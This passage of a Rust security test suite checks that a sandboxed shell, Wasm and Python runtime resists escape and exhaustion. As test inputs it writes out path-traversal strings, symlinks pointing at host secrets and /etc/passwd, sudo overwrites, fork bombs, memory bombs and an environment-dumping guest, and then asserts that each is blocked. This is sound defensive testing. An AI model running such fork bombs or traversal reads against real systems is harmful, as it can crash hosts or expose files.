#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use std::collections::{BTreeMap, HashMap};
use std::future::Future;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use std::pin::Pin;
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use base64::Engine as _;
use http_body_util::Full;
use hyper::body::Bytes;
use percent_encoding::{NON_ALPHANUMERIC, utf8_percent_encode};
use potemkin_net::{
    AllowlistPolicy, ConnectRequest, DnsResolver, HttpClient, HttpRequestMeta, NetAuditEvent,
    NetDecision, NetErrno, NetError, NetworkPolicy, Protocol,
};
use potemkin_packs::PackLoader;
use potemkin_runtime::proc::resolve_guest_env;
use potemkin_runtime::python_bridge::{mount_sitecustomize, python_default_env};
use potemkin_runtime::shell::ShellEngine;
use potemkin_runtime::{
    CancellationToken, CommandRegistry, ExecLimits, ExecOutput, ExitStatus, FdTable,
    HostBridgePolicy, HostCommandBridge, ProcessContext, RuntimeError, RuntimeTelemetryProvider,
    WasmEngine, WasmRunner,
};
use potemkin_vault::{
    EnvPolicy, SandboxVault, SecretRedactor, SecretVisibility, VaultError, VaultLockMode,
};
use potemkin_vfs::{
    HostMount, HostMountMode, MemoryMount, OpenFlags, PosixErrno, ProcessContextInfo,
    SystemTelemetryProvider, VfsMount, VfsPath, VfsSnapshot, VirtualRoot,
};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

const SEC_GUEST_SOURCE: &str = r#"
use std::fs;
use std::io::{self, Write};
use std::net::TcpStream;

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let cmd = args.get(1).map(String::as_str).unwrap_or("noop");
    match cmd {
        "spin" => loop {
            std::hint::black_box(1u64);
        },
        "oom" => {
            let mut blocks: Vec<Vec<u8>> = Vec::new();
            loop {
                let mut v = Vec::new();
                if v.try_reserve_exact(16 * 1024 * 1024).is_err() {
                    std::process::exit(42);
                }
                v.resize(16 * 1024 * 1024, 0xAB);
                blocks.push(v);
                std::hint::black_box(&blocks);
            }
        }
        "flood" => {
            let chunk = "FLOOD_LINE_0123456789_ABCDEFGHIJKLMNOPQRSTUVWXYZ\n";
            let mut out = io::stdout().lock();
            for _ in 0..4096 {
                if out.write_all(chunk.as_bytes()).is_err() {
                    break;
                }
            }
        }
        "try_read" => {
            let path = args.get(2).map(String::as_str).unwrap_or("/missing");
            match fs::read(path) {
                Ok(bytes) => println!("READ_OK:{}", String::from_utf8_lossy(&bytes)),
                Err(e) => {
                    println!("READ_ERR:{:?}", e.kind());
                    std::process::exit(2);
                }
            }
        }
        "try_write" => {
            let path = args.get(2).map(String::as_str).unwrap_or("/ro/x");
            match fs::write(path, b"pwned-by-guest") {
                Ok(()) => println!("WRITE_OK"),
                Err(e) => {
                    println!("WRITE_ERR:{:?}", e.kind());
                    std::process::exit(3);
                }
            }
        }
        "dump_env" => {
            let mut vars: Vec<(String, String)> = std::env::vars().collect();
            vars.sort();
            for (k, v) in vars {
                println!("ENV:{k}={v}");
            }
        }
        "tcp_connect" => {
            let target = args.get(2).map(String::as_str).unwrap_or("127.0.0.1:80");
            match TcpStream::connect(target) {
                Ok(_) => println!("TCP_OK"),
                Err(e) => {
                    println!("TCP_ERR:{:?}", e.kind());
                    std::process::exit(4);
                }
            }
        }
        other => {
            eprintln!("unknown subcommand: {other}");
            std::process::exit(99);
        }
    }
}
"#;

struct SecurityGuests {
    wasip1: Vec<u8>,
    wasip2: Vec<u8>,
}

fn compile_security_guests() -> &'static SecurityGuests {
    static GUESTS: OnceLock<SecurityGuests> = OnceLock::new();
    GUESTS.get_or_init(|| {
        let cache_dir = option_env!("CARGO_TARGET_TMPDIR")
            .map(PathBuf::from)
            .unwrap_or_else(std::env::temp_dir)
            .join("potemkin_security_suite_fixtures");
        std::fs::create_dir_all(&cache_dir).expect("create security fixture cache dir");

        let src_path = cache_dir.join("sec_guest.rs");
        let existing = std::fs::read_to_string(&src_path).ok();
        if existing.as_deref() != Some(SEC_GUEST_SOURCE) {
            std::fs::write(&src_path, SEC_GUEST_SOURCE).expect("write sec_guest.rs");
        }

        let p1_path = cache_dir.join("sec_guest_p1.wasm");
        let p2_path = cache_dir.join("sec_guest_p2.wasm");
        compile_if_needed(&src_path, &p1_path, "wasm32-wasip1");
        compile_if_needed(&src_path, &p2_path, "wasm32-wasip2");

        SecurityGuests {
            wasip1: std::fs::read(&p1_path).expect("read sec_guest_p1.wasm"),
            wasip2: std::fs::read(&p2_path).expect("read sec_guest_p2.wasm"),
        }
    })
}

fn compile_if_needed(src: &Path, out: &Path, target: &str) {
    let needs_rebuild = match (std::fs::metadata(src), std::fs::metadata(out)) {
        (Ok(s), Ok(o)) => match (s.modified(), o.modified()) {
            (Ok(sm), Ok(om)) => sm > om,
            _ => true,
        },
        _ => true,
    };
    if !needs_rebuild {
        return;
    }
    let tmp = out.with_extension("wasm.tmp");
    let status = Command::new("rustc")
        .arg("--edition")
        .arg("2021")
        .arg("--target")
        .arg(target)
        .arg("-O")
        .arg(src)
        .arg("-o")
        .arg(&tmp)
        .status()
        .expect("invoke rustc for security wasm guest");
    assert!(status.success(), "rustc --target {target} failed");
    std::fs::rename(&tmp, out).expect("rename compiled security wasm guest");
}

fn pack_dist_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
        .join("packs")
        .join("cache")
        .join("dist")
}

fn python_pack_available(dist_dir: &Path) -> bool {
    dist_dir.join("python").join("manifest.json").exists()
        && dist_dir.join("python").join("python3.wasm").exists()
}

fn shared_sec_cwasm_cache(dist_dir: &Path) -> &'static Path {
    static CACHE: OnceLock<PathBuf> = OnceLock::new();
    CACHE
        .get_or_init(|| {
            let dir = option_env!("CARGO_TARGET_TMPDIR")
                .map(PathBuf::from)
                .unwrap_or_else(std::env::temp_dir)
                .join("potemkin_security_cwasm_cache");
            std::fs::create_dir_all(&dir).unwrap();
            let engine = WasmEngine::with_cache(Some(&dir), 64).unwrap();
            let vfs = Arc::new(VirtualRoot::new());
            vfs.mount(VfsPath::root(), Arc::new(MemoryMount::new()))
                .unwrap();
            let reg = CommandRegistry::new();
            let loader = PackLoader::with_cache_dir(&dir);
            let pdir = dist_dir.join("python");
            let manifest_bytes = std::fs::read(pdir.join("manifest.json")).unwrap();
            let manifest = PackLoader::parse_manifest(&manifest_bytes).unwrap();
            loader
                .load_from_dir(&pdir, &manifest, &engine, &vfs, &reg)
                .unwrap();
            dir
        })
        .as_path()
}

fn make_sandbox(
    limits: ExecLimits,
    net: Arc<dyn NetworkPolicy>,
    vault: Arc<SandboxVault>,
    extra_env: Option<EnvPolicy>,
) -> (
    ShellEngine,
    ProcessContext,
    Arc<VirtualRoot>,
    Arc<CommandRegistry>,
) {
    let telemetry = Arc::new(RuntimeTelemetryProvider::new(&limits));
    let vfs = Arc::new(
        VirtualRoot::faux_linux(
            "alice",
            Arc::clone(&telemetry) as Arc<dyn SystemTelemetryProvider>,
        )
        .unwrap(),
    );
    let registry = Arc::new(CommandRegistry::new());
    let policy = extra_env.unwrap_or_else(|| EnvPolicy::new("alice"));
    let env = resolve_guest_env("alice", Some(&policy), &vault, &BTreeMap::new()).unwrap();
    let shell = ShellEngine::with_registry(Arc::clone(&registry)).with_telemetry(telemetry);
    let ctx = ProcessContext {
        pid: 100,
        ppid: 1,
        uid: 1000,
        gid: 1000,
        umask: 0o022,
        cwd: VfsPath::new("/home/alice").unwrap(),
        env,
        argv0: "/bin/bash".to_owned(),
        args: Vec::new(),
        fd_table: FdTable::new(),
        vfs: Arc::clone(&vfs),
        net,
        vault,
        events: None,
        limits,
        cancel: CancellationToken::new(),
    };
    (shell, ctx, vfs, registry)
}

fn make_python_sandbox(
    dist_dir: &Path,
    limits: ExecLimits,
    net: Arc<dyn NetworkPolicy>,
    vault: Arc<SandboxVault>,
) -> (ShellEngine, ProcessContext, Arc<VirtualRoot>) {
    let telemetry = Arc::new(RuntimeTelemetryProvider::new(&limits));
    let vfs = Arc::new(
        VirtualRoot::faux_linux(
            "alice",
            Arc::clone(&telemetry) as Arc<dyn SystemTelemetryProvider>,
        )
        .unwrap(),
    );
    let cache_dir = shared_sec_cwasm_cache(dist_dir);
    let wasm_engine = WasmEngine::with_cache(Some(cache_dir), 64).unwrap();
    let registry = Arc::new(CommandRegistry::new());
    let loader = PackLoader::with_cache_dir(cache_dir).with_worker_threads(limits.worker_threads);
    let pdir = dist_dir.join("python");
    let manifest_bytes = std::fs::read(pdir.join("manifest.json")).unwrap();
    let manifest = PackLoader::parse_manifest(&manifest_bytes).unwrap();
    loader
        .load_from_dir(&pdir, &manifest, &wasm_engine, &vfs, &registry)
        .unwrap();
    mount_sitecustomize(&vfs).unwrap();

    let mut policy = EnvPolicy::new("alice");
    for (k, v) in python_default_env("alice") {
        policy = policy.env(k, v);
    }
    let env = resolve_guest_env("alice", Some(&policy), &vault, &BTreeMap::new()).unwrap();
    let shell = ShellEngine::with_registry(registry).with_telemetry(telemetry);
    let ctx = ProcessContext {
        pid: 100,
        ppid: 1,
        uid: 1000,
        gid: 1000,
        umask: 0o022,
        cwd: VfsPath::new("/home/alice").unwrap(),
        env,
        argv0: "/bin/bash".to_owned(),
        args: Vec::new(),
        fd_table: FdTable::new(),
        vfs: Arc::clone(&vfs),
        net,
        vault,
        events: None,
        limits,
        cancel: CancellationToken::new(),
    };
    (shell, ctx, vfs)
}

fn root_proc_ctx() -> ProcessContextInfo {
    ProcessContextInfo {
        pid: 1,
        uid: 0,
        gid: 0,
        umask: 0,
        cwd: VfsPath::root(),
        open_fds: Vec::new(),
    }
}

fn create_host_symlink(target: &Path, link_path: &Path) -> std::io::Result<()> {
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(target, link_path)
    }
    #[cfg(windows)]
    {
        if target.is_dir() {
            std::os::windows::fs::symlink_dir(target, link_path)
        } else {
            std::os::windows::fs::symlink_file(target, link_path)
        }
    }
}

// ============================================================================
// 1. Path Traversal & VFS Confinement + Virtual sudo EROFS + Quota Exhaustion
// ============================================================================

#[tokio::test]
async fn path_traversal_windows_prefixes_nul_and_ro_sudo_erofs() {
    let guests = compile_security_guests();

    // (a) VfsPath rejects Windows drive letters, UNC/extended prefixes, backslashes, NUL bytes.
    let bad_paths = [
        "C:\\Windows\\System32",
        "C:/Windows/System32",
        "D:secret.txt",
        "\\\\?\\C:\\Windows\\System32",
        "//?/foo",
        "//?/C:/Windows",
        "/tmp\\escape",
        "/tmp/bad\0byte",
        "../../etc/passwd",
        "relative/path",
        "",
    ];
    for raw in bad_paths {
        assert!(
            VfsPath::new(raw).is_err(),
            "VfsPath::new unexpectedly accepted adversarial path: {raw:?}"
        );
    }
    for rel in [
        "C:\\Windows",
        "\\\\?\\C:\\foo",
        "//?/foo",
        "bad\\slash",
        "bad\0nul",
    ] {
        assert!(
            VfsPath::root().join(rel).is_err(),
            "VfsPath::join unexpectedly accepted adversarial segment: {rel:?}"
        );
    }

    // (b) HostMount confinement: traversal above HostMount root cannot reach host sibling secret.
    let host_root = tempfile::tempdir().unwrap();
    let secret_sibling = host_root.path().join("host_only_secret.txt");
    std::fs::write(&secret_sibling, b"TOP_SECRET_HOST_ONLY_BYTES").unwrap();

    let ro_dir = host_root.path().join("ro_dir");
    std::fs::create_dir_all(&ro_dir).unwrap();
    std::fs::write(ro_dir.join("public.txt"), b"ro-public-data\n").unwrap();

    let ro_mount = Arc::new(HostMount::open_path(&ro_dir, HostMountMode::ReadOnly).unwrap());

    let (shell, ctx, vfs, _) = make_sandbox(
        ExecLimits::default(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    vfs.mount(VfsPath::new("/ro").unwrap(), ro_mount).unwrap();

    // Direct shell traversal from /ro -> /ro/../../host_only_secret.txt collapses inside VirtualRoot,
    // never touching host_root/host_only_secret.txt.
    let out_trav = shell
        .eval(
            &ctx,
            r#"
            cd /ro
            cat ../../host_only_secret.txt 2>&1 || echo "BLOCKED_TRAVERSAL"
            cat /ro/../host_only_secret.txt 2>&1 || echo "BLOCKED_REL"
            "#,
        )
        .await
        .unwrap();
    let trav_stdout = String::from_utf8_lossy(&out_trav.stdout);
    assert!(!trav_stdout.contains("TOP_SECRET_HOST_ONLY_BYTES"));
    assert!(trav_stdout.contains("BLOCKED_TRAVERSAL"));
    assert!(trav_stdout.contains("BLOCKED_REL"));

    // (c) Passwordless virtual `sudo` (uid=0) MUST NOT bypass ReadOnly HostMount -> EROFS, host unchanged.
    let sudo_out = shell
        .eval(
            &ctx,
            r#"
            sudo id -u
            sudo sh -c 'echo hacked > /ro/public.txt' 2>&1; echo "RC_OVERWRITE=$?"
            sudo sh -c 'echo new > /ro/created.txt' 2>&1; echo "RC_CREATE=$?"
            sudo sh -c 'rm -f /ro/public.txt' 2>&1; echo "RC_RM=$?"
            "#,
        )
        .await
        .unwrap();
    let sudo_stdout = String::from_utf8_lossy(&sudo_out.stdout);
    let sudo_stderr = String::from_utf8_lossy(&sudo_out.stderr);
    assert!(
        sudo_stdout.lines().next() == Some("0"),
        "expected sudo id -u == 0, got: {sudo_stdout}"
    );
    assert!(
        sudo_stdout.contains("RC_OVERWRITE=1") || sudo_stdout.contains("RC_OVERWRITE=2"),
        "sudo overwrite on /ro unexpectedly succeeded: {sudo_stdout} {sudo_stderr}"
    );
    assert!(sudo_stdout.contains("RC_CREATE=1") || sudo_stdout.contains("RC_CREATE=2"));
    assert!(sudo_stdout.contains("RC_RM=1") || sudo_stdout.contains("RC_RM=2"));

    // Verify VirtualRoot with uid=0 returns PosixErrno::Erofs for write/unlink/mkdir/set_mode.
    let root_info = root_proc_ctx();
    let ro_err = vfs
        .open_with_ctx(
            &root_info,
            &VfsPath::new("/ro/public.txt").unwrap(),
            OpenFlags {
                write: true,
                truncate: true,
                ..Default::default()
            },
        )
        .err()
        .expect("uid=0 write on ReadOnly HostMount must fail");
    assert_eq!(ro_err.errno(), PosixErrno::Erofs);

    let mkdir_err = vfs
        .mkdir_with_ctx(&root_info, &VfsPath::new("/ro/subdir").unwrap(), 0o755)
        .expect_err("uid=0 mkdir on ReadOnly HostMount must fail");
    assert_eq!(mkdir_err.errno(), PosixErrno::Erofs);

    let unlink_err = vfs
        .unlink_with_ctx(&root_info, &VfsPath::new("/ro/public.txt").unwrap())
        .expect_err("uid=0 unlink on ReadOnly HostMount must fail");
    assert_eq!(unlink_err.errno(), PosixErrno::Erofs);

    // Wasm (wasip1 & wasip2) running with uid=0 ALSO cannot write to /ro.
    let runner = WasmRunner::new(WasmEngine::new().unwrap(), 2);
    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        let mut wctx = ctx.clone();
        wctx.uid = 0;
        wctx.gid = 0;
        wctx.args = vec!["try_write".to_owned(), "/ro/public.txt".to_owned()];
        let wout = runner
            .run_bytes(wasm_bytes, &wctx, Vec::new(), None)
            .await
            .unwrap();
        assert!(!wout.status.is_success());
        let wstdout = String::from_utf8_lossy(&wout.stdout);
        assert!(
            wstdout.contains("WRITE_ERR:ReadOnlyFilesystem"),
            "expected ReadOnlyFilesystem from uid=0 Wasm guest, got: {wstdout}"
        );

        let mut tctx = ctx.clone();
        tctx.args = vec![
            "try_read".to_owned(),
            "/ro/../../host_only_secret.txt".to_owned(),
        ];
        let tout = runner
            .run_bytes(wasm_bytes, &tctx, Vec::new(), None)
            .await
            .unwrap();
        assert!(!tout.status.is_success());
        assert!(!String::from_utf8_lossy(&tout.stdout).contains("TOP_SECRET_HOST_ONLY_BYTES"));
    }

    // Host files must remain byte-for-byte unchanged.
    assert_eq!(
        std::fs::read_to_string(ro_dir.join("public.txt")).unwrap(),
        "ro-public-data\n"
    );
    assert!(!ro_dir.join("created.txt").exists());
    assert!(!ro_dir.join("subdir").exists());

    // Python traversal check if python3.wasm is built.
    let dist_dir = pack_dist_dir();
    if python_pack_available(&dist_dir) {
        let (py_shell, py_ctx, py_vfs) = make_python_sandbox(
            &dist_dir,
            ExecLimits::default(),
            Arc::new(potemkin_net::DefaultDenyPolicy::new()),
            Arc::new(SandboxVault::new()),
        );
        let ro_m = Arc::new(HostMount::open_path(&ro_dir, HostMountMode::ReadOnly).unwrap());
        py_vfs.mount(VfsPath::new("/ro").unwrap(), ro_m).unwrap();
        let py_out = py_shell
            .eval(
                &py_ctx,
                r#"python3 -c '
for p in ["/ro/../../host_only_secret.txt", "C:\\Windows\\System32\\drivers\\etc\\hosts"]:
    try:
        print(open(p).read())
    except OSError as e:
        print("PY_BLOCKED")
try:
    open("/ro/public.txt", "w").write("x")
except OSError as e:
    print("PY_RO_BLOCKED")
'"#,
            )
            .await
            .unwrap();
        assert!(py_out.status.is_success());
        let py_txt = String::from_utf8_lossy(&py_out.stdout);
        assert!(!py_txt.contains("TOP_SECRET_HOST_ONLY_BYTES"));
        assert_eq!(py_txt.matches("PY_BLOCKED").count(), 2);
        assert!(py_txt.contains("PY_RO_BLOCKED"));
    }
}

#[tokio::test]
async fn memory_mount_byte_and_inode_quota_exhaustion_enospc() {
    // Byte exhaustion
    let byte_capped = Arc::new(MemoryMount::with_quotas(128, 100));
    let (shell, ctx, vfs, _) = make_sandbox(
        ExecLimits::default(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    vfs.mount(VfsPath::new("/capped_bytes").unwrap(), byte_capped.clone())
        .unwrap();

    let mut f = byte_capped
        .open(
            &VfsPath::new("/ok.bin").unwrap(),
            OpenFlags {
                write: true,
                create: true,
                mode: 0o644,
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(f.write(&[0xAA; 100]).unwrap(), 100);
    let err_bytes = f
        .write(&[0xBB; 50])
        .expect_err("exceeding byte quota must fail");
    assert_eq!(err_bytes.errno(), PosixErrno::Enospc);
    drop(f);

    // Existing file preserves valid 100 bytes; unlink frees quota.
    assert_eq!(
        byte_capped
            .stat(&VfsPath::new("/ok.bin").unwrap(), false)
            .unwrap()
            .len,
        100
    );
    byte_capped
        .unlink(&VfsPath::new("/ok.bin").unwrap())
        .unwrap();
    let mut f2 = byte_capped
        .open(
            &VfsPath::new("/recovered.bin").unwrap(),
            OpenFlags {
                write: true,
                create: true,
                mode: 0o644,
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(f2.write(&[0xCC; 120]).unwrap(), 120);

    // Shell redirect exceeding quota fails cleanly without corrupting mount.
    let redir_out = shell
        .eval(
            &ctx,
            "printf '%0200d' 0 > /capped_bytes/too_big.txt 2>&1; echo RC=$?",
        )
        .await
        .unwrap();
    let redir_txt = String::from_utf8_lossy(&redir_out.stdout);
    assert!(
        !redir_txt.contains("RC=0"),
        "redirect should fail: {redir_txt}"
    );

    // Inode exhaustion (root inode is 1, so max_inodes=4 allows 3 entries before Enospc).
    let inode_capped = MemoryMount::with_quotas(1024 * 1024, 4);
    for i in 0..3 {
        let p = VfsPath::new(&format!("/f{i}")).unwrap();
        inode_capped
            .open(
                &p,
                OpenFlags {
                    write: true,
                    create: true,
                    mode: 0o644,
                    ..Default::default()
                },
            )
            .unwrap();
    }
    let err_ino = inode_capped
        .open(
            &VfsPath::new("/f_overflow").unwrap(),
            OpenFlags {
                write: true,
                create: true,
                mode: 0o644,
                ..Default::default()
            },
        )
        .err()
        .expect("exceeding inode quota must fail");
    assert_eq!(err_ino.errno(), PosixErrno::Enospc);
}

// ============================================================================
// 2. Symlink Escape Protection (Pre-Existing & Sandbox-Created Symlinks)
// ============================================================================

#[tokio::test]
async fn symlink_escape_preexisting_and_newly_created_blocked() {
    let guests = compile_security_guests();
    let host_root = tempfile::tempdir().unwrap();
    let secret_dir = host_root.path().join("host_secret_dir");
    std::fs::create_dir_all(&secret_dir).unwrap();
    let secret_file = secret_dir.join("secret.txt");
    std::fs::write(&secret_file, b"HOST_SYMLINK_SECRET_CANARY").unwrap();

    let ro_dir = host_root.path().join("ro_mount");
    let rw_dir = host_root.path().join("rw_mount");
    std::fs::create_dir_all(&ro_dir).unwrap();
    std::fs::create_dir_all(&rw_dir).unwrap();

    // Pre-existing host symlinks inside ro_mount pointing outside mount root.
    let mut created_host_symlinks = false;
    if create_host_symlink(&secret_file, &ro_dir.join("abs_escape")).is_ok()
        && create_host_symlink(
            Path::new("../host_secret_dir/secret.txt"),
            &ro_dir.join("rel_escape"),
        )
        .is_ok()
        && create_host_symlink(Path::new("../host_secret_dir"), &ro_dir.join("dir_escape")).is_ok()
    {
        created_host_symlinks = true;
    }
    let _ = create_host_symlink(Path::new("/etc/passwd"), &ro_dir.join("etc_escape"));

    let ro_mount = Arc::new(HostMount::open_path(&ro_dir, HostMountMode::ReadOnly).unwrap());
    let rw_mount = Arc::new(HostMount::open_path(&rw_dir, HostMountMode::ReadWrite).unwrap());

    if created_host_symlinks {
        // Direct HostMount confinement blocks every escaping pre-existing symlink.
        for link in ["/abs_escape", "/rel_escape", "/dir_escape/secret.txt"] {
            let err = ro_mount
                .open(
                    &VfsPath::new(link).unwrap(),
                    OpenFlags {
                        read: true,
                        ..Default::default()
                    },
                )
                .err()
                .expect("HostMount must block pre-existing escaping symlink");
            assert_eq!(
                err.errno(),
                PosixErrno::Eacces,
                "expected EACCES for {link}, got {err:?}"
            );
            let stat_err = ro_mount
                .stat(&VfsPath::new(link).unwrap(), true)
                .expect_err("HostMount stat(follow=true) must block escaping symlink");
            assert_eq!(stat_err.errno(), PosixErrno::Eacces);
        }
    }

    // Newly created symlinks inside writable HostMount pointing outside the mount root.
    rw_mount
        .symlink(
            "../host_secret_dir/secret.txt",
            &VfsPath::new("/new_rel_escape").unwrap(),
        )
        .unwrap();
    rw_mount
        .symlink(
            &secret_file.to_string_lossy(),
            &VfsPath::new("/new_abs_escape").unwrap(),
        )
        .unwrap();
    rw_mount
        .symlink(
            "..\\host_secret_dir\\secret.txt",
            &VfsPath::new("/new_win_escape").unwrap(),
        )
        .unwrap();

    for link in ["/new_rel_escape", "/new_abs_escape", "/new_win_escape"] {
        let err = rw_mount
            .open(
                &VfsPath::new(link).unwrap(),
                OpenFlags {
                    read: true,
                    ..Default::default()
                },
            )
            .err()
            .expect("HostMount must block newly created escaping symlink");
        assert!(
            matches!(
                err.errno(),
                PosixErrno::Eacces | PosixErrno::Einval | PosixErrno::Enoent
            ),
            "unexpected error for {link}: {err:?}"
        );
    }

    // Wire both mounts into VirtualRoot and verify Shell + Wasm p1/p2 + Python cannot read host secret.
    let (shell, ctx, vfs, _) = make_sandbox(
        ExecLimits::default(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    vfs.mount(VfsPath::new("/ro").unwrap(), ro_mount).unwrap();
    vfs.mount(VfsPath::new("/rw").unwrap(), rw_mount).unwrap();

    let shell_out = shell
        .eval(
            &ctx,
            r#"
            for p in /ro/abs_escape /ro/rel_escape /ro/dir_escape/secret.txt /rw/new_rel_escape /rw/new_abs_escape /rw/new_win_escape; do
                cat "$p" 2>&1 || true
            done
            "#,
        )
        .await
        .unwrap();
    let shell_txt = String::from_utf8_lossy(&shell_out.stdout);
    assert!(
        !shell_txt.contains("HOST_SYMLINK_SECRET_CANARY"),
        "symlink escape leaked host secret via shell: {shell_txt}"
    );

    let runner = WasmRunner::new(WasmEngine::new().unwrap(), 2);
    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        for p in [
            "/ro/abs_escape",
            "/ro/rel_escape",
            "/ro/dir_escape/secret.txt",
            "/rw/new_rel_escape",
            "/rw/new_abs_escape",
        ] {
            let mut wctx = ctx.clone();
            wctx.args = vec!["try_read".to_owned(), p.to_owned()];
            let wout = runner
                .run_bytes(wasm_bytes, &wctx, Vec::new(), None)
                .await
                .unwrap();
            assert!(!wout.status.is_success());
            assert!(!String::from_utf8_lossy(&wout.stdout).contains("HOST_SYMLINK_SECRET_CANARY"));
        }
    }

    let dist_dir = pack_dist_dir();
    if python_pack_available(&dist_dir) {
        let (py_shell, py_ctx, py_vfs) = make_python_sandbox(
            &dist_dir,
            ExecLimits::default(),
            Arc::new(potemkin_net::DefaultDenyPolicy::new()),
            Arc::new(SandboxVault::new()),
        );
        py_vfs
            .mount(
                VfsPath::new("/ro").unwrap(),
                Arc::new(HostMount::open_path(&ro_dir, HostMountMode::ReadOnly).unwrap()),
            )
            .unwrap();
        py_vfs
            .mount(
                VfsPath::new("/rw").unwrap(),
                Arc::new(HostMount::open_path(&rw_dir, HostMountMode::ReadWrite).unwrap()),
            )
            .unwrap();
        let py_out = py_shell
            .eval(
                &py_ctx,
                r#"python3 -c '
import os
for p in ["/ro/abs_escape", "/ro/rel_escape", "/ro/dir_escape/secret.txt", "/rw/new_rel_escape", "/rw/new_abs_escape"]:
    try:
        print(open(p).read())
    except OSError:
        print("BLOCKED")
'"#,
            )
            .await
            .unwrap();
        assert!(!String::from_utf8_lossy(&py_out.stdout).contains("HOST_SYMLINK_SECRET_CANARY"));
    }

    // Host secret file remained untouched.
    assert_eq!(
        std::fs::read_to_string(&secret_file).unwrap(),
        "HOST_SYMLINK_SECRET_CANARY"
    );
}

// ============================================================================
// 3. Resource Exhaustion & DoS (CPU Spin, OOM, Fork Bomb, Pipe Stress, Flood)
// ============================================================================

#[tokio::test]
async fn resource_exhaustion_cpu_spin_oom_fork_bomb_pipe_and_flood() {
    let guests = compile_security_guests();

    // (a) Shell CPU spin loop -> RuntimeError::Timeout
    let spin_limits = ExecLimits {
        wall_timeout: Some(Duration::from_millis(80)),
        ..ExecLimits::default()
    };
    let (shell_spin, ctx_spin, _, _) = make_sandbox(
        spin_limits.clone(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    let t0 = Instant::now();
    let err_sh = shell_spin
        .eval(&ctx_spin, "while true; do :; done")
        .await
        .unwrap_err();
    assert!(
        matches!(err_sh, RuntimeError::Timeout),
        "expected Timeout on shell spin loop, got {err_sh:?}"
    );
    assert!(t0.elapsed() < Duration::from_secs(5));

    // (b) Wasm (wasip1 & wasip2) CPU spin loop -> RuntimeError::Timeout
    //     Use a cached WasmEngine and pre-compile once so timing measures spin preemption, not
    //     first-time Cranelift debug-mode compilation of Rust std.
    let wasm_cache = tempfile::tempdir().unwrap();
    let engine = WasmEngine::with_cache(Some(wasm_cache.path()), 16).unwrap();
    let _ = engine.compile_module(&guests.wasip1).unwrap();
    let _ = engine.compile_component(&guests.wasip2).unwrap();
    let runner = WasmRunner::new(engine, 2);
    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        let mut wctx = ctx_spin.clone();
        wctx.cancel = CancellationToken::new();
        wctx.args = vec!["spin".to_owned()];
        let t1 = Instant::now();
        let werr = runner
            .run_bytes(wasm_bytes, &wctx, Vec::new(), None)
            .await
            .unwrap_err();
        assert!(
            matches!(werr, RuntimeError::Timeout),
            "expected Timeout on wasm spin loop, got {werr:?}"
        );
        assert!(t1.elapsed() < Duration::from_secs(5));
    }

    // (c) Wasm (wasip1 & wasip2) memory bomb -> RuntimeError::MemoryLimit (or clean non-zero trap)
    let oom_limits = ExecLimits {
        max_memory_bytes: Some(32 * 1024 * 1024),
        wall_timeout: Some(Duration::from_secs(10)),
        ..ExecLimits::default()
    };
    let (_, ctx_oom, _, _) = make_sandbox(
        oom_limits,
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        let mut wctx = ctx_oom.clone();
        wctx.args = vec!["oom".to_owned()];
        let res = runner.run_bytes(wasm_bytes, &wctx, Vec::new(), None).await;
        match res {
            Err(RuntimeError::MemoryLimit) => {}
            Ok(out) => {
                // Allocator received ENOMEM from Wasmtime StoreLimits and exited cleanly with 42.
                assert_eq!(
                    out.status.code(),
                    42,
                    "unexpected OOM status: {:?}",
                    out.status
                );
            }
            Err(other) => panic!("unexpected OOM result: {other:?}"),
        }
    }

    // (d) Subshell / fork bomb -> RuntimeError::ProcessLimit
    let fork_limits = ExecLimits {
        max_processes: Some(8),
        max_subshell_depth: Some(4),
        wall_timeout: Some(Duration::from_secs(3)),
        ..ExecLimits::default()
    };
    let (shell_fork, ctx_fork, _, _) = make_sandbox(
        fork_limits,
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    let err_nested = shell_fork
        .eval(&ctx_fork, "( ( ( ( ( echo deep ) ) ) ) )")
        .await
        .unwrap_err();
    assert!(
        matches!(err_nested, RuntimeError::ProcessLimit),
        "expected ProcessLimit on deep subshell, got {err_nested:?}"
    );

    let err_sync_bomb = shell_fork
        .eval(&ctx_fork, "f() { f | f; }; f")
        .await
        .unwrap_err();
    assert!(
        matches!(err_sync_bomb, RuntimeError::ProcessLimit),
        "expected ProcessLimit on pipeline fork bomb, got {err_sync_bomb:?}"
    );

    // Classic async fork bomb `(f() { f | f & }; f)` MUST be bounded and NEVER hang or crash host.
    let t_bomb = Instant::now();
    let async_bomb_res = shell_fork.eval(&ctx_fork, "(f() { f | f & }; f)").await;
    assert!(
        t_bomb.elapsed() < Duration::from_secs(3),
        "async fork bomb hung host!"
    );
    if let Err(e) = async_bomb_res {
        assert!(matches!(
            e,
            RuntimeError::ProcessLimit | RuntimeError::Timeout
        ));
    }

    // (e) Pipe deadlock stress:
    //     1) High-volume > bounded pipe capacity (64 chunks) across 3 concurrent stages
    //        without backpressure deadlock.
    //     2) Early consumer close (broken pipe) terminates fast without hanging.
    let pipe_limits = ExecLimits {
        wall_timeout: Some(Duration::from_secs(5)),
        max_output_bytes: Some(256 * 1024),
